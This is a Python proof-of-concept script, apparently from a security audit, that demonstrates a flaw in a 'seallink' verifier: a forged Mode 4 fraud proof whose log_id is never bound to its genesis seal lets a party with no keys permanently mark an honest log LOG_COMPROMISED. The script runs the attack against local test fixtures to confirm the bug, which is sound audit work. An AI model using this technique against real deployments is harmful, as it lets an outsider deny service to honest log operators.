#!/usr/bin/env python3
"""
LOGS-01 (BLOCKER): Mode 4 `invalid_checkpoint_chain` genesis `cp_next_raw_hex` path
does NOT bind the fraud proof's top-level `log_id` to its `genesis_seal_outpoint`,
letting ANY third party permanently brick ANY honest `0x14` log by name.

Claim: `verify_log_fraud` in the Mode 4 branch where `cp_next_raw_hex` is supplied and
`cp_prev` is ABSENT (the `seq == 1` genesis sub-branch) authenticates only:
  (a) the attacker-chosen `genesis_seal_outpoint` tx satisfies Witness Profile W, and
  (b) `cp_next_txid` is a confirmed 0x14 OP_RETURN committing SHA256(cp_next_raw_hex)
      spending that `genesis_seal_outpoint`, and
  (c) `cp_next_raw_hex` fails SPEC-01 wire/schema validation.
It NEVER calls `compute_log_id(...)`/`_auth_cp(...)`, so the top-level `log_id` (which is
the closure subject) is completely attacker-asserted and unbound to `genesis_seal_outpoint`.
A verified fraud writes a durable `LOG_COMPROMISED` closure keyed to that `log_id`, which
`registry/refusal-codes.json` marks `creates_closure: true, retryable: false` and SPEC-05 §6
says "unconditionally block[s] 100% of acts, releases, and credentials of log_id across all
verifier modes."

Normative citations:
  - spec/SPEC-05-contracts-and-credentials.md:205 (Mode 4 genesis cp_next_raw_hex: "matches the
    confirmed 0x14 commitment on a tx spending genesis_seal_outpoint and fails SPEC-01
    wire/schema validation"); :197 ("log_id issuer identity is derived from ... cp_next.issuer
    in Mode 4") -- impossible here because cp_next is unparseable raw hex with no cp_prev.
  - tools/seallink_verifier.py:9942-9953 (genesis raw-hex branch; no _auth_cp / compute_log_id)
  - tools/seallink_verifier.py:10015-10031 (unconditional LOG_COMPROMISED closure keyed by
    top-level log_id)

Scenario: attacker holds NO victim key. Attacker publishes their OWN throwaway genesis seal +
one 0x14 tx committing malformed JSON bytes, then submits a fraud proof labeled with the
VICTIM's honest log_id. A stateful verifier (journal) that admitted a victim credential a
moment ago now permanently refuses it with LOG_COMPROMISED.
"""
import sys, os, copy, json

def _find_repo():
    d = os.path.abspath(os.path.dirname(__file__))
    while d != "/":
        if os.path.exists(os.path.join(d, "tools", "seallink_verifier.py")):
            return d
        d = os.path.dirname(d)
    raise SystemExit("repo root not found")

REPO = _find_repo()
for a in sys.argv[1:]:
    if a.startswith("--repo"):
        REPO = a.split("=", 1)[1] if "=" in a else sys.argv[sys.argv.index(a) + 1]
sys.path.insert(0, os.path.join(REPO, "tools"))
sys.dont_write_bytecode = True

import seallink_ref as sl
import seallink_verifier as sv
import build_refusal_matrix as rm
import build_draft11_suite as d11

GEN = rm.GENESIS_MAIN


def main() -> int:
    # 1. Build an honest victim cred log (operator holds its own keys; attacker knows none of them).
    eco = d11._build_log_ecosystem("victim", role="cred", with_4_checkpoints=True)
    ch = copy.deepcopy(eco["chain_at_cp2"])
    victim_log_id = eco["log_id"]

    log_ctx = {
        "checkpoint": eco["cp1_env"], "checkpoint_txid": eco["cp1_tx"], "batch_proof": eco["b1_proof"],
        "head_checkpoint": eco["cp2_env"], "head_checkpoint_txid": eco["cp2_tx"],
        "checkpoints_proof": eco["cp1_in_cp2_proof"],
        "smt_proof": sl.smt_prove({}, eco["denial_key"]),
    }

    # 2. Attacker fabricates a COMPLETELY INDEPENDENT throwaway log: own genesis seal (own key),
    #    own 0x14 tx committing malformed (non-checkpoint) JSON bytes. No victim material used.
    atk = d11._kp("logs01-attacker")
    atk_pol = {"kind": "key", "pk": atk["comp"]}
    atk_gen_tx = d11._h32("logs01-atk-gen")
    atk_cp_tx = d11._h32("logs01-atk-cpnext")
    malformed = b'{"not":"a checkpoint"}'  # fails seallink-log-checkpoint/1 wire/schema validation
    ch["txs"][atk_gen_tx] = {
        "confirmed_height": 749995,
        "outputs": {"0": {"script_pubkey_hex": d11._spk_hex(atk_pol), "spent_by_txid": atk_cp_tx}},
    }
    ch["txs"][atk_cp_tx] = {
        "confirmed_height": 749998,
        "inputs": [rm.make_policy_input(atk_gen_tx, 0, atk_pol)],
        "opreturn_hex": sl.encode_opreturn(0x14, sl.sha256(malformed).hex()).hex(),
        "outputs": {},
    }

    # 3. Fraud proof: top-level log_id = VICTIM's; genesis_seal_outpoint = ATTACKER's throwaway.
    fraud = {
        "type": "seallink-log-fraud/1", "network": "main", "genesis": GEN, "role": "cred",
        "log_id": victim_log_id,                                   # <-- victim log, closure subject
        "genesis_seal_outpoint": {"txid": atk_gen_tx, "vout": 0},  # <-- attacker's own seal
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_next_raw_hex": malformed.hex(),
        "cp_next_txid": atk_cp_tx,
    }

    rm.normalize_chain_fixture(ch, wire_context={"log_ctx": log_ctx, "credential": eco["item_env"], "fraud": fraud},
                               upgrade_witness_w=True, strip_bare_opreturn=False)

    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GEN, operator_min_depth=1, enforce_schemas=True)
    j = sv.FencedJournal(d11._h32("logs01-journal"), chain_scope=("main", GEN))

    # Baseline: the victim credential verifies cleanly.
    r_before = v.verify_credential(eco["item_env"], None, sv.ChainView(ch), log_ctx=copy.deepcopy(log_ctx), journal=j)
    print(f"[before] victim credential: {r_before.verdict} {r_before.refusal_code}")

    # Attacker's fraud proof against the VICTIM log using only attacker-owned chain data.
    r_fraud = v.verify_log_fraud(fraud, sv.ChainView(ch), journal=j)
    print(f"[attack] verify_log_fraud: {r_fraud.verdict} {r_fraud.refusal_code} "
          f"closure_cause={r_fraud.details.get('closure_cause')} log_id={r_fraud.details.get('log_id')}")
    closed = {k: c["cause"] for k, c in j.closures.items()}
    print(f"[attack] journal closures now: {closed}")

    # Aftermath: the victim credential is permanently (non-retryable) bricked.
    r_after = v.verify_credential(eco["item_env"], None, sv.ChainView(ch), log_ctx=copy.deepcopy(log_ctx), journal=j)
    print(f"[after ] victim credential: {r_after.verdict} {r_after.refusal_code}")

    ok = (
        r_before.verdict == "ADMIT"
        and r_fraud.verdict == "ADMIT"
        and r_fraud.details.get("closure_cause") == "LOG_COMPROMISED"
        and r_fraud.details.get("log_id") == victim_log_id
        and r_after.verdict == "REFUSE"
        and r_after.refusal_code == "LOG_COMPROMISED"
    )
    if ok:
        print("CONFIRMED: Mode 4 genesis cp_next_raw_hex never binds fraud.log_id to genesis_seal_outpoint; "
              "a third party with no victim keys permanently closes (LOG_COMPROMISED) an honest log.")
        return 0
    print("NOT REPRODUCED: expected ADMIT->ADMIT(close)->REFUSE LOG_COMPROMISED chain not observed.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
